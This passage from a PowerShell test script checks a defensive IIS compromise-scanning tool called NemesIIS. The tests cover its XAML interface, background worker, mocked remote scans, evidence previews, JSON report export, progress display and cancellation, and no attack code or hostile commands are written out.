        $node -is [Management.Automation.Language.AssignmentStatementAst] -and $node.Left.Extent.Text -eq '[xml]$xaml'
    }, $true)
    [xml]$markup = $xamlAssignment.Right.Expression.Value
    Assert-Equal $markup.DocumentElement.LocalName 'Window' 'UI XAML is well-formed XML'
    Assert-Equal $markup.DocumentElement.GetAttribute('WindowState') 'Maximized' 'Application starts maximized'
    Assert-True ($null -ne $markup.SelectSingleNode("//*[local-name()='ComboBoxItem' and @Content='IIS server']")) 'Standalone IIS server role is available'
    Assert-True ($markup.DocumentElement.GetAttribute('Title') -notmatch 'Niall Brady') 'Author metadata moved out of window title'
    $ns = New-Object System.Xml.XmlNamespaceManager($markup.NameTable)
    $ns.AddNamespace('w', 'http://schemas.microsoft.com/winfx/2006/xaml/presentation')
    $ns.AddNamespace('x', 'http://schemas.microsoft.com/winfx/2006/xaml')
    Assert-True ($null -ne $markup.SelectSingleNode("//w:TextBox[@x:Name='AspNetTempPaths']", $ns)) 'Custom ASP.NET cache input is available'
    $scanProgress = $markup.SelectSingleNode("//w:TextBlock[@x:Name='ScanProgress']", $ns)
    Assert-True ($null -ne $scanProgress -and $scanProgress.GetAttribute('Text') -match 'Elapsed: 00:00:00.*Current server: Not started') 'Elapsed time and current server are visible before scanning'
    $selectedTarget = $markup.SelectSingleNode("//w:TextBlock[@x:Name='SelectedResultTarget']", $ns)
    Assert-True ($null -ne $selectedTarget -and $selectedTarget.GetAttribute('Text') -match 'target: none') 'The evidence pane identifies which result target is selected'
    $runNode = $ast.Find({
        param($node)
        $node -is [Management.Automation.Language.InvokeMemberExpressionAst] -and
            $node.Expression.Extent.Text -eq '$controls.Run' -and $node.Member.Value -eq 'Add_Click'
    }, $true)
    Assert-True ($runNode.Extent.Text.Contains('$controls.AspNetTempPaths.Text')) 'Run action passes custom ASP.NET roots to the worker'
    Assert-True ($runNode.Extent.Text.Contains('[hashtable]::Synchronized') -and $runNode.Extent.Text.Contains('[Diagnostics.Stopwatch]::StartNew()')) 'A new run resets shared progress and starts a fresh elapsed timer'
    $versionLabel = $markup.SelectSingleNode("//w:TextBlock[@x:Name='VersionLabel']", $ns)
    Assert-Equal $versionLabel.GetAttribute('Grid.Column') '1' 'Version occupies the right-hand status column'
    Assert-Equal $versionLabel.GetAttribute('HorizontalAlignment') 'Right' 'Version is aligned to the bottom right'
    Assert-Equal $versionLabel.GetAttribute('VerticalAlignment') 'Bottom' 'Version is aligned with the bottom edge'
    $versionAssignment = $ast.Find({
        param($node)
        $node -is [Management.Automation.Language.AssignmentStatementAst] -and
            $node.Left.Extent.Text -eq '$controls.VersionLabel.Text'
    }, $true)
    Assert-True ($versionAssignment.Extent.Text.Contains('$script:NemesIISVersion')) 'Version label uses the shared version'
    Assert-True ($null -ne $markup.SelectSingleNode("//w:Button[@x:Name='Incident']", $ns)) 'Incident guidance is always accessible'
    $incidentNode = $ast.Find({
        param($node)
        $node -is [Management.Automation.Language.InvokeMemberExpressionAst] -and
            $node.Expression.Extent.Text -eq '$controls.Incident' -and $node.Member.Value -eq 'Add_Click'
    }, $true)
    Assert-True ($incidentNode.Extent.Text.Contains('$button.Tag = $script:NemesIISMachineKeyUrl')) 'Incident dialog links to the shared Microsoft guidance'
    Assert-True ($incidentNode.Extent.Text.Contains('Start-Process -FilePath ([string]$sender.Tag) -ErrorAction Stop')) 'Incident dialog opens the linked guidance and reports failures'
    $notice = $markup.SelectSingleNode("//w:TextBlock[@x:Name='IncidentNotice']", $ns)
    Assert-Equal $notice.GetAttribute('Visibility') 'Collapsed' 'Investigation notice starts hidden'
    Assert-True ($notice.GetAttribute('Text') -match 'not proof of compromise') 'Investigation notice does not claim compromise'
    $attackNotice = $markup.SelectSingleNode("//w:TextBlock[@x:Name='AttackNotice']", $ns)
    Assert-True ($attackNotice.GetAttribute('Visibility') -eq 'Collapsed' -and $attackNotice.GetAttribute('Text') -match 'does not prove execution') 'Attack notice starts hidden and distinguishes requests from compromise'
    $completeNode = $ast.Find({
        param($node)
        $node -is [Management.Automation.Language.FunctionDefinitionAst] -and $node.Name -eq 'Complete-Run'
    }, $true)
    Assert-True ($completeNode.Extent.Text.Contains('Get-NemesIISAttackAlert -Results @($state.Results)') -and $completeNode.Extent.Text.Contains("'Likely NemesIIS attack requests', 'OK', 'Warning'")) 'Completed and partial runs summarize attack results in one warning'
    Assert-True ($completeNode.Extent.Text.Contains('Select-FirstAttackResult')) 'After the alert, the first attack result is selected'
    $disclaimer = $markup.SelectSingleNode("//w:TextBlock[contains(@Text, 'Findings are evidence - not proof of protection or compromise.')]", $ns)
    Assert-True ($null -ne $disclaimer) 'Evidence disclaimer is visible on the main window'
    $statusColumn = $markup.SelectSingleNode("//w:DataGridTemplateColumn[@Header='Status']", $ns)
    Assert-True ($null -ne $statusColumn) 'Result status uses a colored, text-labelled template'
    foreach ($case in @(
        @{ Status = 'Completed'; Background = '#DDF4DF' },
        @{ Status = 'Review'; Background = '#FFF1BC' },
        @{ Status = 'Warning'; Background = '#FFF1BC' },
        @{ Status = 'Error'; Background = '#FBDDDD' },
        @{ Status = 'Action required'; Background = '#FBDDDD' }
    )) {
        $trigger = $statusColumn.SelectSingleNode(".//w:DataTrigger[@Value='$($case.Status)']", $ns)
        Assert-True ($null -ne $trigger) "Status $($case.Status) has a visual indicator"
        $background = $trigger.SelectSingleNode("w:Setter[@Property='Background']", $ns)
        Assert-Equal $background.GetAttribute('Value') $case.Background "Status $($case.Status) uses the intended colour"
        Assert-Equal $trigger.GetAttribute('Binding') '{Binding Status}' 'Colour is based on the actual returned status'
    }
    $statusText = $statusColumn.SelectSingleNode(".//w:TextBlock[@Text='{Binding Status}']", $ns)
    Assert-True ($null -ne $statusText) 'Status remains readable independently of colour'
    Assert-True ($null -ne $markup.SelectSingleNode("//w:TextBlock[contains(@Text, 'not a security pass')]", $ns)) 'Legend clarifies that green is not a security pass'
    $aboutNode = $ast.Find({
        param($node)
        $node -is [Management.Automation.Language.InvokeMemberExpressionAst] -and
            $node.Expression.Extent.Text -eq '$controls.About' -and $node.Member.Value -eq 'Add_Click'
    }, $true)
    $aboutSource = $aboutNode.Extent.Text
    Assert-Equal ([regex]::Matches($aboutSource, 'Niall Brady')).Count 1 'About uses the full name only on the Author line'
    Assert-True ($aboutSource.Contains("Niall's article describes")) 'About uses casual article attribution'
    Assert-True ($aboutSource.Contains('$script:NemesIISCMGGuidanceUrl')) 'About links directly to the Microsoft CMG guidance'
    Assert-True ($aboutSource.Contains('$script:NemesIISWizUrl')) 'About links to the artifact research'
    $workerAssignment = $ast.Find({
        param($node)
        $node -is [Management.Automation.Language.AssignmentStatementAst] -and $node.Left.Extent.Text -eq '$workerScript'
    }, $true)
    $worker = $workerAssignment.Right.Expression.ScriptBlock.GetScriptBlock()
    $options.LogPath = $temp; $options.CheckIds = @('Indicators', 'StatusSummary')
    $workerProgress = [hashtable]::Synchronized(@{ CurrentTarget = 'Starting...' })
    $pipeline = [powershell]::Create()
    try {
        [void]$pipeline.AddScript($worker.ToString()).AddArgument((Join-Path $PSScriptRoot 'NemesIIS.Checks.ps1')).
            AddArgument(@('localhost')).AddArgument($options).AddArgument($workerProgress)
        $inputData = New-Object 'Management.Automation.PSDataCollection[psobject]'
        $inputData.Complete()
        $outputData = New-Object 'Management.Automation.PSDataCollection[psobject]'
        $handle = $pipeline.BeginInvoke($inputData, $outputData)
        [void]$pipeline.EndInvoke($handle)
        Assert-Equal $pipeline.Streams.Error.Count 0 'Actual background worker completes without errors'
        Assert-Equal $outputData.Count 2 'Background output includes selected checks'
        Assert-Equal $outputData[0].Target 'localhost' 'Worker associates results with requested server'
        Assert-True $outputData[0].Truncated 'Worker preserves evidence limit'
        Assert-True ($outputData[0].EvidenceText -match 'fixture.log') 'Worker prepares evidence before returning a selectable row'
        Assert-True $outputData[0].InvestigationLead 'Positive indicator count is an investigation lead'
        Assert-True ($outputData[0].EvidenceText.Contains($script:NemesIISIncidentGuidance)) 'Lead preview includes incident guidance'
        Assert-True ($outputData[0].EvidenceText.Contains($script:NemesIISMachineKeyUrl)) 'Lead preview includes the Microsoft instructions'
        foreach ($checkId in @('Indicators', 'WebFiles', 'AdditionalFiles', 'IISProcesses', 'PostPatchProcesses', 'WormTasks')) {
            $fixture = $outputData[0].PSObject.Copy()
            $fixture.CheckId = $checkId; $fixture.Status = 'Warning'; $fixture.Total = 1; $fixture.Details = @()
            $converted = ConvertTo-NemesIISViewResult -Result $fixture -Target 'localhost'
            Assert-True $converted.InvestigationLead "Positive $checkId result is a lead even when retained details are unavailable"
            Assert-True ($converted.EvidenceText.Contains($script:NemesIISIncidentGuidance)) "Positive $checkId preview includes guidance"
            Assert-Equal $converted.Status 'Warning' 'Guidance does not change the result status'
            Assert-Equal $converted.Total 1 'Guidance does not change the result count'
        }
        foreach ($case in @(
            @{ CheckId = 'Indicators'; Status = 'Review'; Total = 0 },
            @{ CheckId = 'Indicators'; Status = 'Error'; Total = 1 },
            @{ CheckId = 'PatchAssessment'; Status = 'Action required'; Total = 1 },
            @{ CheckId = 'StatusSummary'; Status = 'Warning'; Total = 10 },
            @{ CheckId = 'ResponseLines'; Status = 'Review'; Total = 10 }
        )) {
            $fixture = $outputData[0].PSObject.Copy()
            $fixture.CheckId = $case.CheckId; $fixture.Status = $case.Status; $fixture.Total = $case.Total
            $converted = ConvertTo-NemesIISViewResult -Result $fixture -Target 'localhost'
            Assert-True (-not $converted.InvestigationLead) "$($case.CheckId) $($case.Status) is not an automatic compromise lead"
            Assert-True (-not $converted.EvidenceText.Contains($script:NemesIISIncidentGuidance)) 'Non-lead preview does not suggest suspicion'
            Assert-True (-not $converted.EvidenceText.Contains($script:NemesIISMachineKeyUrl)) 'Non-lead preview does not display incident instructions'
        }
        & {
            $receiveNode = $ast.Find({
                param($node)
                $node -is [Management.Automation.Language.FunctionDefinitionAst] -and $node.Name -eq 'Receive-Results'
            }, $true)
            $receive = $receiveNode.Body.GetScriptBlock()
            $controls = @{
                IncidentNotice = [pscustomobject]@{ Visibility = 'Collapsed' }
                AttackNotice = [pscustomobject]@{ Visibility = 'Collapsed' }
            }
            $state = @{
                Output = @($outputData[1], [pscustomobject]@{ Status = 'Error' })
                Results = New-Object 'System.Collections.ObjectModel.ObservableCollection[object]'
                Seen = 0; ErrorsSeen = 0; Progress = @{ CurrentTarget = 'Starting...' }
                Worker = [pscustomobject]@{ Streams = [pscustomobject]@{ Error = @(); Progress = @() } }
            }
            & $receive
            Assert-Equal $controls.IncidentNotice.Visibility 'Collapsed' 'Ordinary results and errors do not display the notice'
            $state.Output += $outputData[0]
            & $receive
            Assert-Equal $state.Results.Count 3 'Receiving a lead does not add or remove results'
            Assert-Equal $controls.IncidentNotice.Visibility 'Visible' 'Receiving a lead displays the notice'
            Assert-Equal $controls.AttackNotice.Visibility 'Collapsed' 'An ordinary lead does not display the attack warning'
            $state.Output += $attackView
            & $receive
            Assert-Equal $controls.AttackNotice.Visibility 'Visible' 'Receiving a likely attack result displays the persistent warning'
        }
        $reportAssignment = $ast.Find({
            param($node)
            $node -is [Management.Automation.Language.AssignmentStatementAst] -and $node.Left.Extent.Text -eq '$report'
        }, $true)
        $roundTrip = & {
            $microsoftUrl = 'https://example.test/microsoft'; $blogUrl = 'https://example.test/blog'
            $securityBlogUrl = 'https://example.test/security-blog'
            $state = @{
                RunStatus = 'Completed'; Started = 'start'; Finished = 'finish'; Targets = @('localhost')
                Options = $options; Results = $outputData
            }
            $report = & ([scriptblock]::Create($reportAssignment.Extent.Text + "`n" + '$report'))
            ConvertTo-Json -InputObject $report -Depth 12 | ConvertFrom-Json
        }
        Assert-Equal $roundTrip.Results.Count 2 'JSON report preserves result array'
        Assert-Equal $roundTrip.Results[0].Details.Count 1 'JSON report preserves evidence'
        Assert-Equal $roundTrip.IncidentGuidance $script:NemesIISIncidentGuidance 'Actual JSON report includes incident guidance'
        Assert-Equal $roundTrip.MachineKeyGuidanceUrl $script:NemesIISMachineKeyUrl 'Actual JSON report includes the Microsoft instructions'
        Assert-Equal $roundTrip.CMGGuidanceUrl $script:NemesIISCMGGuidanceUrl 'Actual JSON report includes Microsoft CMG guidance'
        Assert-Equal $roundTrip.AspNetArtifactResearchUrl $script:NemesIISWizUrl 'Actual JSON report includes artifact research'
        Assert-True $roundTrip.Results[0].InvestigationLead 'JSON report identifies investigation leads'
        Assert-True ($null -eq $roundTrip.Results[0].PSObject.Properties['EvidenceText']) 'JSON export omits the preview only'
    }
    finally { $pipeline.Dispose() }

    $workerAttackRoot = Join-Path $temp 'worker-attack'
    [void](New-Item -ItemType Directory -Path $workerAttackRoot)
    $workerAttackLog = Join-Path $workerAttackRoot 'attack.log'
    [IO.File]::WriteAllLines($workerAttackLog, [string[]]$attackLines[0..1])
    $attackPipeline = [powershell]::Create()
    try {
        $workerAttackOptions = $options.Clone()
        $workerAttackOptions.CheckIds = @('NemesIISAttackRequests'); $workerAttackOptions.LogPath = $workerAttackRoot
        [void]$attackPipeline.AddScript($worker.ToString()).AddArgument((Join-Path $PSScriptRoot 'NemesIIS.Checks.ps1')).
            AddArgument(@('localhost')).AddArgument($workerAttackOptions).AddArgument($workerProgress)
        $workerAttackResults = @($attackPipeline.Invoke())
        Assert-Equal $attackPipeline.Streams.Error.Count 0 'Attack check completes in the actual background worker'
        Assert-True ($workerAttackResults.Count -eq 1 -and $workerAttackResults[0].Status -eq 'Action required' -and $workerAttackResults[0].InvestigationLead) 'Background worker returns a high-priority attack finding'
        Assert-True ((Get-NemesIISAttackAlert -Results $workerAttackResults) -match 'localhost') 'Background results produce the end-of-run target alert'
        $attackJson = ConvertTo-Json -InputObject $workerAttackResults[0] -Depth 8 | ConvertFrom-Json
        Assert-True ($attackJson.Details[0].Indicator -match 'constructor' -and $attackJson.Details[0].Line -match '404') 'Attack reason and original evidence survive JSON export'
    }
    finally {
        $attackPipeline.Dispose()
        Remove-Item -LiteralPath $workerAttackLog
        Remove-Item -LiteralPath $workerAttackRoot
    }

    $savedSystemRoot = [Environment]::GetEnvironmentVariable('SystemRoot')
    $aspPipeline = [powershell]::Create()
    try {
        [Environment]::SetEnvironmentVariable('SystemRoot', $temp)
        $workerAspOptions = $options.Clone()
        $workerAspOptions.CheckIds = @('AspNetArtifacts'); $workerAspOptions.AspNetTempPaths = @($aspRoot)
        [void]$aspPipeline.AddScript($worker.ToString()).AddArgument((Join-Path $PSScriptRoot 'NemesIIS.Checks.ps1')).
            AddArgument(@('localhost')).AddArgument($workerAspOptions).AddArgument($workerProgress)
        $workerAspResults = @($aspPipeline.Invoke())
        Assert-Equal $aspPipeline.Streams.Error.Count 0 'Artifact scan completes in the actual background worker'
        Assert-True ($workerAspResults.Count -eq 1 -and $workerAspResults[0].Total -eq 9 -and $workerAspResults[0].InvestigationLead) 'Worker collects custom cache matches and exposes incident guidance'
        Assert-True ((ConvertTo-Json -InputObject $workerAspResults[0].Details -Depth 5) -notmatch 'private-marker') 'Worker evidence never exports fixture payload contents'
    }
    finally {
        $aspPipeline.Dispose()
        [Environment]::SetEnvironmentVariable('SystemRoot', $savedSystemRoot)
    }

    $decoratedDate = [datetime]'2026-12-12'
    $decoratedDate = Add-Member -InputObject $decoratedDate -MemberType ScriptProperty -Name UnsafeGetter `
        -Value { throw 'An evidence date getter must not run on the UI thread.' } -PassThru
    $largeDetails = @(for ($i = 0; $i -lt 500; $i++) {
        [pscustomobject]@{ LineNumber = $i + 1; Line = ('x' * 2000); InstalledOn = $decoratedDate }
    })
    $largeResult = [pscustomobject]@{
        Server = 'mock'; Role = 'Primary server'; CheckId = 'ResponseLines'; Check = 'HTTP response evidence'
        Status = 'Review'; Summary = 'Large evidence fixture'; Total = 600; Details = $largeDetails
        Truncated = $true; CheckedAt = '2026-12-13T20:00:00'; Seconds = 1.0
    }
    $viewResult = ConvertTo-NemesIISViewResult -Result $largeResult -Target 'localhost'
    Assert-Equal $viewResult.Details.Count 500 'Preview cap does not discard retained evidence'
    Assert-Equal $viewResult.Total 600 'Preview formatting does not change matching count'
    Assert-True ($viewResult.Details[0].InstalledOn -is [string]) 'Decorated dates reduced to scalar ISO text'
    Assert-True $viewResult.PreviewTruncated 'Large preview explicitly marked shortened'
    Assert-True ($viewResult.EvidenceText.Length -le 64000) 'Preview enforces the exact character limit'
    Assert-True ($viewResult.EvidenceText -match 'Export the JSON report') 'Shortened preview explains how to access full evidence'
    $retained = ConvertTo-Json -InputObject $viewResult.Details -Depth 4 | ConvertFrom-Json
    Assert-Equal $retained.Count 500 'All retained evidence survives JSON serialization'
    Assert-Equal $retained[499].Line.Length 2000 'Final evidence row remains complete'
    $largeResult.Details = @([pscustomobject]@{ PackageState = [DayOfWeek]::Friday; InstalledOn = $decoratedDate; Count = 3 })
    $remotedResult = [Management.Automation.PSSerializer]::Deserialize(
        [Management.Automation.PSSerializer]::Serialize($largeResult))
    $remoteView = ConvertTo-NemesIISViewResult -Result $remotedResult -Target 'dp.example.test'
    Assert-True ($remoteView.EvidenceText -match 'Selected target: dp\.example\.test' -and $remoteView.EvidenceText -match 'Reported computer: mock') 'Prepared evidence identifies its target and reported computer'
    $remoteEvidence = ConvertTo-Json -InputObject $remoteView.Details -Depth 4 | ConvertFrom-Json
    Assert-Equal $remoteEvidence[0].PackageState 'Friday' 'Remoted enums retain readable state names'
    Assert-True ($remoteView.Details[0].InstalledOn -is [string]) 'Remoted dates remain scalar text'
    Assert-Equal $remoteEvidence[0].Count 3 'Remoted numeric evidence remains scalar'
    $selectionNode = $ast.Find({
        param($node)
        $node -is [Management.Automation.Language.InvokeMemberExpressionAst] -and
            $node.Expression.Extent.Text -eq '$controls.Results' -and $node.Member.Value -eq 'Add_SelectionChanged'
    }, $true)
    $selectionHandler = $selectionNode.Arguments[0].ScriptBlock.GetScriptBlock()
    $selectionRow = [pscustomobject]@{ Target = 'localhost'; Server = 'PRIMARY01'; CheckId = 'ResponseLines'; EvidenceText = $viewResult.EvidenceText }
    $selectionRow | Add-Member -MemberType ScriptProperty -Name Details -Value {
        throw 'Result selection must not read or serialize raw evidence.'
    }
    $controls = @{
        Results = [pscustomobject]@{ SelectedItem = $selectionRow }
        Details = [pscustomobject]@{ Text = '' }
        SelectedResultTarget = [pscustomobject]@{ Text = '' }
    }
    $selectionWatch = [Diagnostics.Stopwatch]::StartNew()
    for ($i = 0; $i -lt 100; $i++) { & $selectionHandler }
    $selectionWatch.Stop()
    Assert-Equal $controls.Details.Text $viewResult.EvidenceText 'Actual selection handler displays prepared evidence'
    Assert-Equal $controls.SelectedResultTarget.Text 'Selected result target: localhost | Reported computer: PRIMARY01' 'Local evidence identifies both target and reporting computer'
    Assert-True ($selectionWatch.ElapsedMilliseconds -lt 2000) '100 selections finish within two seconds without raw-evidence getters'
    $controls.Results.SelectedItem = [pscustomobject]@{ Target = 'web.example.test'; Server = 'WEB01'; CheckId = 'Indicators'; EvidenceText = 'Remote evidence' }
    & $selectionHandler
    Assert-Equal $controls.SelectedResultTarget.Text 'Selected result target: web.example.test | Reported computer: WEB01' 'Selecting a remote row updates the evidence target'
    Assert-Equal $controls.Details.Text 'Remote evidence' 'Selecting a remote row displays the corresponding evidence'
    $controls.Results.SelectedItem = [pscustomobject]@{ Target = 'bad.example.test'; Server = 'bad.example.test'; CheckId = 'Connection'; EvidenceText = 'Access denied' }
    & $selectionHandler
    Assert-Equal $controls.SelectedResultTarget.Text 'Selected result target: bad.example.test' 'Connection errors do not claim a target reported its computer name'
    $controls.Results.SelectedItem = $null
    & $selectionHandler
    Assert-Equal $controls.Details.Text 'Access denied' 'Clearing selection does not throw or erase evidence'
    & {
        $selectNode = $ast.Find({
            param($node)
            $node -is [Management.Automation.Language.FunctionDefinitionAst] -and $node.Name -eq 'Select-FirstAttackResult'
        }, $true)
        $select = $selectNode.Body.GetScriptBlock()
        $grid = [pscustomobject]@{ SelectedItem = $null; ScrolledItem = $null }
        $grid | Add-Member ScriptMethod ScrollIntoView { param($Item) $this.ScrolledItem = $Item }
        $controls = @{ Results = $grid }
        $state = @{ Results = @($outputData[0], $attackView) }
        & $select
        Assert-True ($grid.SelectedItem -eq $attackView -and $grid.ScrolledItem -eq $attackView) 'Alert selects and scrolls to the first actual attack result'
    }
    Write-Output "PASS: Bounded previews, complete evidence export and 100 result selections ($($selectionWatch.ElapsedMilliseconds) ms)"

    $remoteMocks = @'
function New-PSSessionOption {
    param($OpenTimeout, $OperationTimeout)
    @{ OpenTimeout = $OpenTimeout; OperationTimeout = $OperationTimeout }
}
function Invoke-Command {
    param($ComputerName, $Authentication, $SessionOption, $ScriptBlock, $ArgumentList, $ErrorAction)
    if ($Authentication -ne 'Kerberos') { throw 'Unexpected authentication' }
    if ($ComputerName -eq 'bad.example.test') { throw 'Mock connection failed' }
    & $ScriptBlock $ArgumentList
}
'@
    $remotePipeline = [powershell]::Create()
    try {
        [void]$remotePipeline.AddScript($remoteMocks + "`n" + '$worker = {' + $worker.ToString() + '}; & $worker @args').
            AddArgument((Join-Path $PSScriptRoot 'NemesIIS.Checks.ps1')).
            AddArgument(@('bad.example.test', 'dp.example.test')).AddArgument($options).AddArgument($workerProgress)
        $remoteResults = @($remotePipeline.Invoke())
        Assert-Equal $remotePipeline.Streams.Error.Count 0 'Remote dispatch handles connection failures explicitly'
        Assert-Equal $remoteResults.Count 3 'Other servers continue after connection failure'
        Assert-Equal $remoteResults[0].Status 'Error' 'Connection failure not presented as success'
        Assert-Equal $remoteResults[1].Target 'dp.example.test' 'Remote results retain requested target'
        Assert-Equal $remoteResults[1].CheckId 'Indicators' 'Remote script receives selected check options'
    }
    finally { $remotePipeline.Dispose() }
    Write-Output 'PASS: UI XML, real background runspace, mocked remote dispatch and JSON evidence export'

    $progressMocks = @'
function New-PSSessionOption {
    param($OpenTimeout, $OperationTimeout)
    @{}
}
function Invoke-Command {
    param($ComputerName, $Authentication, $SessionOption, $ScriptBlock, $ArgumentList, $ErrorAction)
    Start-Sleep -Milliseconds 1200
    if ($ComputerName -eq 'first.example.test') { throw 'Mock connection failed' }
    & $ScriptBlock $ArgumentList
}
'@
    $progressPipeline = [powershell]::Create()
    try {
        $sharedProgress = [hashtable]::Synchronized(@{ CurrentTarget = 'Starting...' })
        [void]$progressPipeline.AddScript($progressMocks + "`n" + '$worker = {' + $worker.ToString() + '}; & $worker @args').
            AddArgument((Join-Path $PSScriptRoot 'NemesIIS.Checks.ps1')).
            AddArgument(@('first.example.test', 'second.example.test', 'third.example.test')).AddArgument($options).
            AddArgument($sharedProgress)
        $progressInput = New-Object 'Management.Automation.PSDataCollection[psobject]'
        $progressInput.Complete()
        $progressOutput = New-Object 'Management.Automation.PSDataCollection[psobject]'
        $progressHandle = $progressPipeline.BeginInvoke($progressInput, $progressOutput)
        $deadline = (Get-Date).AddSeconds(10)
        while ($sharedProgress.CurrentTarget -ne 'first.example.test (1 of 3)' -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 10 }
        Assert-True ($sharedProgress.CurrentTarget -eq 'first.example.test (1 of 3)' -and $progressOutput.Count -eq 0 -and -not $progressHandle.IsCompleted) 'Current server is reported before a slow connection produces any results'
        & {
            $receiveNode = $ast.Find({
                param($node)
                $node -is [Management.Automation.Language.FunctionDefinitionAst] -and $node.Name -eq 'Receive-Results'
            }, $true)
            $updateNode = $ast.Find({
                param($node)
                $node -is [Management.Automation.Language.FunctionDefinitionAst] -and $node.Name -eq 'Update-ScanProgress'
            }, $true)
            $receive = $receiveNode.Body.GetScriptBlock()
            $update = $updateNode.Body.GetScriptBlock()
            $controls = @{
                IncidentNotice = [pscustomobject]@{ Visibility = 'Collapsed' }
                AttackNotice = [pscustomobject]@{ Visibility = 'Collapsed' }
                ScanProgress = [pscustomobject]@{ Text = '' }
            }
            $state = @{
                Output = $progressOutput; Results = New-Object 'System.Collections.ObjectModel.ObservableCollection[object]'
                Seen = 0; ErrorsSeen = 0; Progress = $sharedProgress; Worker = $progressPipeline
                CurrentTarget = 'Starting...'; Stopwatch = [pscustomobject]@{ Elapsed = [timespan]::FromSeconds(90061) }
            }
            & $receive
            & $update
            Assert-Equal $controls.ScanProgress.Text 'Elapsed: 25:01:01 | Current server: first.example.test (1 of 3)' 'Progress shows elapsed hours beyond one day and the active server'
            $deadline = (Get-Date).AddSeconds(10)
            while ($sharedProgress.CurrentTarget -ne 'second.example.test (2 of 3)' -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 10 }
            Assert-True (-not $progressHandle.IsCompleted) 'Second target is observed while scanning is still running'
            & $receive
            & $update
            Assert-Equal $controls.ScanProgress.Text 'Elapsed: 25:01:01 | Current server: second.example.test (2 of 3)' 'Progress advances after the first connection fails'
            $deadline = (Get-Date).AddSeconds(10)
            while ($sharedProgress.CurrentTarget -ne 'third.example.test (3 of 3)' -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 10 }
            Assert-True (-not $progressHandle.IsCompleted) 'Third target is observed while scanning is still running'
            & $receive
            & $update
            Assert-Equal $controls.ScanProgress.Text 'Elapsed: 25:01:01 | Current server: third.example.test (3 of 3)' 'Progress advances to the third server before its checks finish'
            [void]$progressPipeline.EndInvoke($progressHandle)
            & $receive
            & $update
            Assert-Equal $state.Results.Count 5 'Server progress never becomes a scan result'
            $state.CurrentTarget = 'None (Cancelled)'
            & $update
            Assert-True ($controls.ScanProgress.Text -match '25:01:01.*None \(Cancelled\)') 'Final display retains elapsed time without claiming a server is still scanning'
        }
    }
    finally { $progressPipeline.Dispose() }
    & {
        foreach ($name in @('Receive-Results', 'Update-ScanProgress', 'Complete-Run')) {
            $definition = $ast.Find({
                param($node)
                $node -is [Management.Automation.Language.FunctionDefinitionAst] -and $node.Name -eq $name
            }, $true)
            . ([scriptblock]::Create($definition.Extent.Text))
        }
        function Set-Running { param([bool]$Running) }
        $timer = [pscustomobject]@{}
        $timer | Add-Member ScriptMethod Stop {}
        $mockWorker = [pscustomobject]@{ Streams = [pscustomobject]@{ Error = @(); Progress = @() } }
        $mockWorker | Add-Member ScriptMethod EndInvoke { param($Handle) }
        $mockWorker | Add-Member ScriptMethod Dispose {}
        $controls = @{
            Status = [pscustomobject]@{ Text = '' }
            ScanProgress = [pscustomobject]@{ Text = '' }
        }
        $stopwatch = [Diagnostics.Stopwatch]::StartNew()
        $state = @{
            Worker = $mockWorker; Handle = 'mock'; StopHandle = $null; Output = @()
            Results = New-Object 'System.Collections.ObjectModel.ObservableCollection[object]'
            Seen = 0; ErrorsSeen = 0; Progress = @{ CurrentTarget = 'first.example.test (1 of 2)' }; RunStatus = 'Running'
            Finished = $null; Stopwatch = $stopwatch; CurrentTarget = 'first.example.test (1 of 2)'
        }
        Complete-Run 'Cancelled'
        Assert-True (-not $stopwatch.IsRunning -and $state.RunStatus -eq 'Cancelled') 'Cancellation stops the elapsed timer and preserves run status'
        Assert-True ($controls.ScanProgress.Text -match 'Elapsed: \d{2}:\d{2}:\d{2} \| Current server: None \(Cancelled\)') 'Cancellation leaves the final elapsed time visible'
    }
    Write-Output 'PASS: Live server progress, elapsed duration and failure transition'

    $blockedFixture = Join-Path $temp 'blocked-checks.ps1'
    "throw (New-Object System.Management.Automation.PSSecurityException 'AuthorizationManager check failed.')" |
        Set-Content -LiteralPath $blockedFixture
    foreach ($path in @((Join-Path $temp 'missing-checks.ps1'), $blockedFixture)) {
        $initialization = [powershell]::Create()
        try {
            [void]$initialization.AddScript($worker.ToString()).AddArgument($path).
                AddArgument(@('localhost')).AddArgument($options).AddArgument($workerProgress)
            $rows = @($initialization.Invoke())
            Assert-Equal $initialization.Streams.Error.Count 0 'Initialization failure reported as explicit result'
            Assert-Equal $rows.Count 1 'Initialization failure emits one result and stops checks'
            Assert-Equal $rows[0].Status 'Error' 'Initialization failure is not success-shaped'
            Assert-Equal $rows[0].CheckId 'WorkerInitialization' 'Initialization failure distinguished from server connection'
            if ($path -eq $blockedFixture) {
                Assert-True ($rows[0].Summary -match 'Unblock-File') 'Authorization error includes downloaded-file remediation'
                Assert-True ($rows[0].Summary -match 'do not bypass') 'Authorization remediation preserves security policy'
            }
            else {
                Assert-True ($rows[0].Summary.Contains($path)) 'Missing companion error identifies the exact path'
            }
        }
        finally { $initialization.Dispose() }
    }
    Write-Output 'PASS: Missing/unauthorized companion script errors are actionable and retained'

    $cancellation = [powershell]::Create()
    try {
        [void]$cancellation.AddScript("'partial'; Start-Sleep -Seconds 30")
        $inputData = New-Object 'Management.Automation.PSDataCollection[psobject]'
        $inputData.Complete()
        $outputData = New-Object 'Management.Automation.PSDataCollection[psobject]'
        $handle = $cancellation.BeginInvoke($inputData, $outputData)
        $deadline = (Get-Date).AddSeconds(5)
        while ($outputData.Count -eq 0 -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 10 }
        Assert-Equal $outputData.Count 1 'Partial evidence emitted before cancellation'
        $stopHandle = $cancellation.BeginStop($null, $null)
        $cancellation.EndStop($stopHandle)
        try { [void]$cancellation.EndInvoke($handle) }
        catch {
            Assert-True ($_.Exception.InnerException -is [Management.Automation.PipelineStoppedException]) 'Expected stop exception recognized'
        }
        Assert-Equal $outputData[0] 'partial' 'Asynchronous cancellation preserves partial output'
    }
    finally { $cancellation.Dispose() }
    Write-Output 'PASS: Nonblocking cancellation and retained partial results'

    $launcherPath = Join-Path $PSScriptRoot 'Start-NemesIIS.cmd'
    $launcherLines = Get-Content -LiteralPath $launcherPath
    $commandLine = $launcherLines | Where-Object { $_ -match ' -Command "' }
    Assert-True ($launcherLines -contains 'set "NEMESIIS_POWERSHELL=%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe"') 'Launcher uses the fixed Windows PowerShell installation path, independently of the app version'
